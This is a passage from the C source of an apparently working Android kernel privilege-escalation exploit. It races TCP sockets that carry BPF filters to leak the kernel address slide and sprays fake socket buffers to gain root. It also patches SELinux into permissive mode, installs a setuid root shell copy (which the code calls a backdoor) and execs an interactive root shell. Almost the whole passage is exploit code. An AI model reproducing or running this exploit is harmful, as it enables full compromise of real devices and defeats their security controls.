				int saved = put < 0 ? errno : EIO;

				close(source);
				close(target);
				return saved;
			}
			done += put;
		}
	}
	if (got < 0) {
		int saved = errno;

		close(source);
		close(target);
		return saved;
	}
	close(source);
	if (fchown(target, 0, shell_operator_gid) != 0 ||
	    fchmod(target, 04750) != 0) {
		int saved = errno;

		close(target);
		return saved;
	}
	if (close(target) != 0)
		return errno;
	return 0;
}

static void shell_release_helper(void)
{
	if (kill(shell_helper_pid, SIGUSR1) != 0)
		perror("root-shell: kill helper");
}

static void shell_hand_over(void)
{
	int error_number;

	if (shell_helper_pid <= 0) {
		printf("ROOT_SHELL unavailable: helper was never started\n");
		return;
	}
	error_number = shell_install_setuid_copy();
	if (error_number != 0) {
		printf("ROOT_SHELL install failed: %s\n",
		       strerror(error_number));
		return;
	}
	printf("ROOT_SHELL installed=%s mode=04750 owner=0:%u; "
	       "handing over to helper pid=%d\n",
	       SHELL_HELPER_PATH, (unsigned int)shell_operator_gid,
	       (int)shell_helper_pid);
	fflush(stdout);
	shell_release_helper();

	{
		struct timespec slice = { .tv_sec = 0, .tv_nsec = 100000000L };
		struct stat probe;
		unsigned int waited;

		for (waited = 0U; waited < 100U; waited++) {
			int status;
			pid_t reaped;

			if (stat(SHELL_HELPER_PATH, &probe) != 0)
				return;

			reaped = waitpid(shell_helper_pid, &status, WNOHANG);
			if (reaped == shell_helper_pid || (reaped < 0 && errno == ECHILD))
				break;
			(void)nanosleep(&slice, NULL);
		}
		if (unlink(SHELL_HELPER_PATH) == 0)
			printf("ROOT_SHELL hand-off failed; removed %s so no "
			       "setuid backdoor is left behind\n", SHELL_HELPER_PATH);
		else
			printf("ROOT_SHELL hand-off failed and %s could NOT be "
			       "removed (%s) -- delete it manually\n",
			       SHELL_HELPER_PATH, strerror(errno));
		fflush(stdout);
	}
}

static _Noreturn void full_emit_flag_and_pause(unsigned int stage_index)
{
	unsigned int index;

	alarm(0);
	/* Keep every hazardous socket fd alive in a separate task.  execve
	 * closes all CLOEXEC fds in this task; without this keeper the
	 * teardown of the corrupted/stale TCP sockets can panic the kernel
	 * right after the root shell starts. */
	full_spawn_fd_keeper();
	printf("\n[+] UID hit: uid=%u euid=%u gid=%u\n",
	       (unsigned int)getuid(), (unsigned int)geteuid(),
	       (unsigned int)getgid());
	printf("[+] RESULT root uid=%u euid=%u stage=%u\n",
	       (unsigned int)getuid(), (unsigned int)geteuid(),
	       stage_index + 1U);
	fflush(stdout);
	if (setresgid(0, 0, 0) != 0)
		perror("setresgid");
	if (setresuid(0, 0, 0) != 0)
		perror("setresuid");
	printf("[+] after setresuid: uid=%u euid=%u gid=%u egid=%u\n",
	       (unsigned int)getuid(), (unsigned int)geteuid(),
	       (unsigned int)getgid(), (unsigned int)getegid());
	fflush(stdout);
	{
		char *const argv[] = { (char *)"sh", (char *)"-i", NULL };
		static char *const envp[] = {
			(char *)"HOME=/data/local/tmp",
			(char *)"USER=root",
			(char *)"LOGNAME=root",
			(char *)"SHELL=/system/bin/sh",
			(char *)"TERM=xterm-256color",
			(char *)"PATH=/system/bin:/system/xbin:/vendor/bin:"
			"/sbin:/usr/sbin:/usr/bin:/bin",
			NULL
		};

		execve("/system/bin/sh", argv, envp);
		{
			int saved_errno = errno;

			perror("execve /system/bin/sh");
			_exit(200 + (saved_errno & 0x1f));
		}
	}
	(void)index;
	for (;;)
		pause();
}

struct self_morph_arg {
	int listener;
	atomic_int go;
	int result;
	int saved_errno;
};

static void *self_morph_thread(void *opaque)
{
	struct self_morph_arg *arg = opaque;
	struct sockaddr unspecified;

	while (atomic_load_explicit(&arg->go, memory_order_acquire) == 0)
		cpu_relax_local();
	{
		uint64_t end = monotonic_ns() + UINT64_C(15000);
		while (monotonic_ns() < end)
			cpu_relax_local();
	}
	memset(&unspecified, 0, sizeof(unspecified));
	unspecified.sa_family = AF_UNSPEC;
	arg->result = connect(arg->listener, &unspecified, sizeof(unspecified));
	arg->saved_errno = arg->result == 0 ? 0 : errno;
	return NULL;
}

static void self_test_victim_exact(const struct sock_filter *filter,
				   int with_morph)
{
	struct sockaddr_in6 address;
	struct sock_fprog program;
	struct self_morph_arg marg;
	pthread_t thread_id;
	socklen_t address_length = sizeof(address);
	unsigned char *buffer;
	uint64_t begin_ns, end_ns;
	ssize_t sent;
	int listener = -1, client = -1;
	int one = 1, zero = 0, timeout_ms = 1000;
	int saved = 0;
	int morph_ok = 0;
	size_t j;

	buffer = malloc(801U);
	if (buffer == NULL)
		return;
	buffer[0] = (unsigned char)'P';
	for (j = 1; j + 3U < 801U; j += 4U) {
		buffer[j + 0U] = 4;
		buffer[j + 1U] = 0;
		buffer[j + 2U] = 1;
		buffer[j + 3U] = 0;
	}
	listener = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (listener < 0) { saved = errno; goto out; }
	if (setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(listener, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(listener, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(listener, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(listener, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms, sizeof(timeout_ms)) != 0) {
		saved = errno; goto out;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = 0;
	address.sin6_addr = in6addr_any;
	if (bind(listener, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(listener, 16) != 0 ||
	    getsockname(listener, (struct sockaddr *)&address, &address_length) != 0) {
		saved = errno; goto out;
	}
	address.sin6_addr = in6addr_loopback;
	program.len = (unsigned short)hot_filter_length;
	program.filter = (struct sock_filter *)filter;
	if (setsockopt(listener, SOL_SOCKET, SO_ATTACH_FILTER, &program, sizeof(program)) != 0) {
		saved = errno; goto out;
	}
	client = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (client < 0) { saved = errno; goto out; }
	if (setsockopt(client, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0) {
		saved = errno; goto out;
	}
	saved = connect_until(client, (struct sockaddr *)&address, sizeof(address), deadline_after_ms(500));
	if (saved != 0) goto out;
	memset(&marg, 0, sizeof(marg));
	marg.result = -1;
	if (with_morph) {
		atomic_init(&marg.go, 0);
		marg.listener = listener;
		marg.result = -1;
		marg.saved_errno = 0;
		if (pthread_create(&thread_id, NULL, self_morph_thread, &marg) != 0) {
			saved = errno; goto out;
		}
		morph_ok = 1;
	}
	begin_ns = monotonic_ns();
	if (with_morph)
		atomic_store_explicit(&marg.go, 1, memory_order_release);
	sent = send(client, buffer, 801U, MSG_DONTWAIT | MSG_NOSIGNAL);
	end_ns = monotonic_ns();
	if (with_morph) {
		pthread_join(thread_id, NULL);
		morph_ok = 0;
	}
	fprintf(stderr,
		"diag: victim-exact morph=%d cpu=%d send_us=%.1f rc=%zd errno=%d morph_rc=%d morph_errno=%d\n",
		with_morph, sched_getcpu(),
		(double)(end_ns - begin_ns) / 1000.0, sent,
		sent == 801 ? 0 : errno, marg.result, marg.saved_errno);
out:
	if (with_morph && morph_ok) {
		atomic_store_explicit(&marg.go, 1, memory_order_release);
		pthread_join(thread_id, NULL);
	}
	if (saved != 0)
		fprintf(stderr, "diag: victim-exact morph=%d setup_errno=%d\n", with_morph, saved);
	if (client >= 0) close(client);
	if (listener >= 0) close(listener);
	free(buffer);
}

struct self_test_case {
	const char *name;
	unsigned int length;
	int marker;
	int nonblock;
	int nodelay;
	int defer_accept;
	int dontwait;
};

static void self_test_hot_filter(const struct sock_filter *filter)
{
	static const struct self_test_case cases[] = {
		{ "P1401-blk", 1401U, 'P', 0, 0, 0, 0 },
		{ "P801-blk", 801U, 'P', 0, 0, 0, 0 },
		{ "P401-blk", 401U, 'P', 0, 0, 0, 0 },
		{ "old-exact", 801U, 'P', 1, 1, 1, 1 },
		{ "nodelay", 801U, 'P', 0, 1, 0, 1 },
		{ "defer", 801U, 'P', 0, 0, 1, 1 },
		{ "dontwait", 801U, 'P', 0, 0, 0, 1 },
		{ "nonblock", 801U, 'P', 1, 0, 0, 0 },
		{ "Z1401-blk", 1401U, 'Z', 0, 0, 0, 0 },
	};
	unsigned int i;

	for (i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
		const struct self_test_case *tc = &cases[i];
		unsigned char *buffer = NULL;
		struct sockaddr_in6 address;
		struct sock_fprog program;
		socklen_t address_length = sizeof(address);
		uint64_t begin_ns, end_ns;
		ssize_t sent;
		int listener = -1;
		int client = -1;
		int saved = 0;
		int one = 1;
		size_t j;

		buffer = malloc(tc->length);
		if (buffer == NULL)
			return;
		buffer[0] = (unsigned char)tc->marker;
		for (j = 1; j + 3U < tc->length; j += 4U) {
			buffer[j + 0U] = 4;
			buffer[j + 1U] = 0;
			buffer[j + 2U] = 1;
			buffer[j + 3U] = 0;
		}
		listener = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (listener < 0) {
			saved = errno;
			goto one_done;
		}
		if (tc->defer_accept &&
		    setsockopt(listener, IPPROTO_TCP, TCP_DEFER_ACCEPT,
			       &one, sizeof(one)) != 0) {
			saved = errno;
			goto one_done;
		}
		memset(&address, 0, sizeof(address));
		address.sin6_family = AF_INET6;
		address.sin6_addr = in6addr_loopback;
		address.sin6_port = 0;
		if (bind(listener, (struct sockaddr *)&address,
			 sizeof(address)) != 0 ||
		    listen(listener, 8) != 0 ||
		    getsockname(listener, (struct sockaddr *)&address,
				&address_length) != 0) {
			saved = errno;
			goto one_done;
		}
		program.len = (unsigned short)hot_filter_length;
		program.filter = (struct sock_filter *)filter;
		if (setsockopt(listener, SOL_SOCKET, SO_ATTACH_FILTER,
			       &program, sizeof(program)) != 0) {
			saved = errno;
			goto one_done;
		}
		client = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC |
				(tc->nonblock ? SOCK_NONBLOCK : 0), 0);
		if (client < 0) {
			saved = errno;
			goto one_done;
		}
		if (tc->nodelay &&
		    setsockopt(client, IPPROTO_TCP, TCP_NODELAY,
			       &one, sizeof(one)) != 0) {
			saved = errno;
			goto one_done;
		}
		if (tc->nonblock) {
			int result = connect(client, (struct sockaddr *)&address,
					     sizeof(address));
			if (result != 0) {
				struct pollfd pfd;
				int socket_error = 0;
				socklen_t elen = sizeof(socket_error);
				if (errno != EINPROGRESS) {
					saved = errno;
					goto one_done;
				}
				pfd.fd = client;
				pfd.events = POLLOUT;
				pfd.revents = 0;
				if (poll(&pfd, 1, 1000) <= 0 ||
				    getsockopt(client, SOL_SOCKET, SO_ERROR,
					       &socket_error, &elen) != 0 ||
				    socket_error != 0) {
					saved = socket_error != 0 ? socket_error : ETIMEDOUT;
					goto one_done;
				}
			}
		} else if (connect(client, (struct sockaddr *)&address,
				   sizeof(address)) != 0) {
			saved = errno;
			goto one_done;
		}
		begin_ns = monotonic_ns();
		sent = send(client, buffer, tc->length,
			    MSG_NOSIGNAL | (tc->dontwait ? MSG_DONTWAIT : 0));
		end_ns = monotonic_ns();
		fprintf(stderr,
			"diag: self2 name=%s len=%u nb=%d nd=%d defer=%d dw=%d cpu=%d send_us=%.1f rc=%zd errno=%d\n",
			tc->name, tc->length, tc->nonblock, tc->nodelay,
			tc->defer_accept, tc->dontwait, sched_getcpu(),
			(double)(end_ns - begin_ns) / 1000.0, sent,
			sent == (ssize_t)tc->length ? 0 : errno);
	one_done:
		if (saved != 0)
			fprintf(stderr,
				"diag: self2 name=%s setup_errno=%d\n",
				tc->name, saved);
		if (client >= 0)
			close(client);
		if (listener >= 0)
			close(listener);
		free(buffer);
	}
}

int main(void)
{
	struct distinct_config config;
	struct full_leak_stage leak_stages[FULL_LEAK_MAX_STAGES];
	struct full_exploit_stage warmup_stage;
	struct full_exploit_stage selinux_stages[FULL_FINAL_MAX_STAGES];
	struct full_exploit_stage exploit_stages[FULL_FINAL_MAX_STAGES];
	struct cred_snapshot credentials;
	struct sock_filter *filter;
	uint64_t start_ns;
	uint64_t slide = 0;
	unsigned int cpu_count;
	unsigned int stage_index;
	int cpu_ring[4];
	int old_cpu;
	int morph_cpu;
	int v_cpu;
	int q_cpu;
	int error_number;
	bool have_slide = false;

	/* Detach our executable pathname immediately so a later retry can
	 * overwrite the same path even while an old fd-keeper still maps the
	 * previous inode (otherwise ETXTBSY: Text file busy). */
	(void)unlink("/data/local/tmp/.uar419_shizuku.bin");
	if (geteuid() == 0 && getuid() != 0)
		shell_become_root();

	config.attempts = DISTINCT_DEFAULT_ATTEMPTS;
	config.delay_us = DISTINCT_DEFAULT_DELAY_US;
	config.delay_step_us = 0U;
	config.lead_ns = DISTINCT_DEFAULT_LEAD_NS;
	config.lead_step_ns = 0U;
	config.q_lag_ns = DISTINCT_DEFAULT_Q_LAG_NS;
	config.v_lag_ns = DISTINCT_DEFAULT_V_LAG_NS;
	config.x_divs = DISTINCT_DEFAULT_X_DIVS;
	config.port_offset = 0U;
	memset(leak_stages, 0, sizeof(leak_stages));
	memset(&warmup_stage, 0, sizeof(warmup_stage));
	memset(selinux_stages, 0, sizeof(selinux_stages));
	memset(exploit_stages, 0, sizeof(exploit_stages));
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.port_offset = 0U;
	setvbuf(stdout, NULL, _IOLBF, 0);
	install_signal_handlers();
	{
		int progress_fd = open("/data/local/tmp/.uar419_progress.log",
				       O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);

		if (progress_fd >= 0)
			close(progress_fd);
	}
	start_ns = monotonic_ns();
	(void)unlink("/data/local/tmp/.uar419_progress.log");
	distinct_progress("native start pid=%d", (int)getpid());
	global_deadline_ns = start_ns +
		(uint64_t)GLOBAL_RUNTIME_SEC * UINT64_C(1000000000);
	alarm(GLOBAL_RUNTIME_SEC);

	error_number = check_inherited_fds();
	if (error_number != 0)
		fprintf(stderr, "note: inherited fd audit: %s (continuing)\n",
			strerror(error_number));
	if (read_credentials(&credentials) != 0)
		fprintf(stderr, "note: /proc/self/status unreadable (continuing)\n");
	else if (!credentials_are_safe(&credentials))
		fprintf(stderr, "note: starting from a privileged or unusual "
			"credential (continuing)\n");
	error_number = check_initial_namespaces();
	if (error_number != 0)
		fprintf(stderr, "note: not in PID 1 user/net namespaces: %s "
			"(continuing)\n", strerror(error_number));
	dump_status_diag("startup");
	dump_optmem_diag();
	error_number = check_loopback_up();
	if (error_number != 0)
		fprintf(stderr, "note: loopback check: %s (continuing)\n",
			strerror(error_number));
	distinct_choose_cpus(&old_cpu, &morph_cpu, &v_cpu, &q_cpu,
			     &cpu_count);
	if (cpu_count < 4U) {
		fprintf(stderr, "refusing to run: four usable CPUs required, "
			"%u available\n", cpu_count);
		return EXIT_FAILURE;
	}
	cpu_ring[0] = old_cpu;
	cpu_ring[1] = morph_cpu;
	cpu_ring[2] = v_cpu;
	cpu_ring[3] = q_cpu;
	fprintf(stderr,
		"diag: cpus allowed=%u old=%d(freq=%ld) morph=%d(freq=%ld) v=%d(freq=%ld) q=%d(freq=%ld)\n",
		cpu_count, old_cpu, distinct_cpu_freq_khz(old_cpu),
		morph_cpu, distinct_cpu_freq_khz(morph_cpu),
		v_cpu, distinct_cpu_freq_khz(v_cpu),
		q_cpu, distinct_cpu_freq_khz(q_cpu));

	filter = distinct_build_hot_filter(config.x_divs);
	if (filter == NULL) {
		perror("build hot filter");
		return EXIT_FAILURE;
	}
	fprintf(stderr, "diag: hot filter mode=nlattr classic_insns=%u nlattr_calls=408 payload_len=%u attrs=%u x_divs=%u\n",
		hot_filter_length, (unsigned int)DISTINCT_OLD_PAYLOAD_LEN,
		(unsigned int)DISTINCT_HOT_ATTR_COUNT, config.x_divs);
	pin_current_thread(old_cpu);
	self_test_hot_filter(filter);
	self_test_victim_exact(filter, 0);
	self_test_victim_exact(filter, 1);

	for (stage_index = 0; stage_index < FULL_LEAK_MAX_STAGES;
	     stage_index++) {
		int leak_old_cpu = cpu_ring[0];
		int leak_morph_cpu = cpu_ring[1];
		int leak_v_cpu = cpu_ring[2];
		int leak_q_cpu = cpu_ring[3];

		if (full_run_leak_stage(&leak_stages[stage_index], stage_index,
					&config, filter, leak_old_cpu,
					leak_morph_cpu, leak_v_cpu, leak_q_cpu,
					&slide)) {
			config.delay_us =
				leak_stages[stage_index].race.used_delay_us;
			config.delay_step_us = 0U;
			config.lead_ns =
				leak_stages[stage_index].race.used_lead_ns;
			config.lead_step_ns = 0U;
			have_slide = true;
			break;
		}
	}
	if (!have_slide)
		distinct_quarantine("all independent leak stages exhausted",
				    false);
	distinct_progress("LEAK OK slide=0x%llx", (unsigned long long)slide);

	distinct_progress("final warmup begin");
	(void)full_run_exploit_stage(&warmup_stage, 0U, true, false,
				     FULL_LEAK_MAX_STAGES, &config, filter,
				     cpu_ring[0], cpu_ring[1], cpu_ring[2],
				     cpu_ring[3], slide);
	distinct_progress("final warmup done");

	/* Run the root phase FIRST on the fresh heap: after the SELinux phase
	 * the keeper holds 24k kmalloc-512 objects, which changes slab reclaim
	 * and makes the root-stage fake skb spray miss on 6GB devices.  With
	 * init_cred the LSM committing hook returns early (sid == osid ==
	 * SECINITSID_KERNEL), and the resulting uid=0 kernel cred writes
	 * /sys/fs/selinux/enforce=0 itself before exec'ing the shell. */
	distinct_progress("root phase begin (first, clean heap)");
	for (stage_index = 0; stage_index < FULL_FINAL_MAX_STAGES;
	     stage_index++) {
		int final_old_cpu = cpu_ring[0];
		int final_morph_cpu = cpu_ring[1];
		int final_v_cpu = cpu_ring[2];
		int final_q_cpu = cpu_ring[3];

		if (full_run_exploit_stage(&exploit_stages[stage_index],
					   stage_index, false, false,
					   FULL_LEAK_MAX_STAGES +
					   FULL_FINAL_MAX_STAGES,
					   &config, filter,
					   final_old_cpu, final_morph_cpu,
					   final_v_cpu, final_q_cpu,
					   slide))
			full_emit_flag_and_pause(stage_index);
	}
	/* Fallback: root phase missed, try the SELinux patch (fresh-boot path). */
	distinct_progress("selinux phase begin");
	if (full_selinux_is_permissive()) {
		distinct_progress("SELINUX already permissive, root shell can exec directly");
	} else {
		distinct_progress("SELinux enforcing: running selinux_state patch phase");
		for (stage_index = 0; stage_index < FULL_FINAL_MAX_STAGES;
		     stage_index++) {
			if (full_run_exploit_stage(&selinux_stages[stage_index],
						   stage_index, false, true,
						   FULL_LEAK_MAX_STAGES,
						   &config, filter,
						   cpu_ring[0], cpu_ring[1],
						   cpu_ring[2], cpu_ring[3],
						   slide))
				break;
		}
		if (!full_selinux_is_permissive())
			distinct_quarantine("SELinux still enforcing after selinux phase",
					    false);
		distinct_progress("SELINUX patch succeeded, relocating selinux fds to keeper");
		if (full_isolate_fds_to_keeper() != 0)
			distinct_quarantine("selinux fd keeper fork failed", false);
	}
	for (stage_index = 0; stage_index < FULL_FINAL_MAX_STAGES;
	     stage_index++) {
		int final_old_cpu = cpu_ring[0];
		int final_morph_cpu = cpu_ring[1];
		int final_v_cpu = cpu_ring[2];
		int final_q_cpu = cpu_ring[3];

		if (full_run_exploit_stage(&exploit_stages[stage_index],
					   stage_index, false, false,
					   FULL_LEAK_MAX_STAGES +
					   FULL_FINAL_MAX_STAGES,
					   &config, filter,
					   final_old_cpu, final_morph_cpu,
					   final_v_cpu, final_q_cpu,
					   slide))
			full_emit_flag_and_pause(stage_index);
	}
	distinct_quarantine("all independent final stages exhausted", false);
}
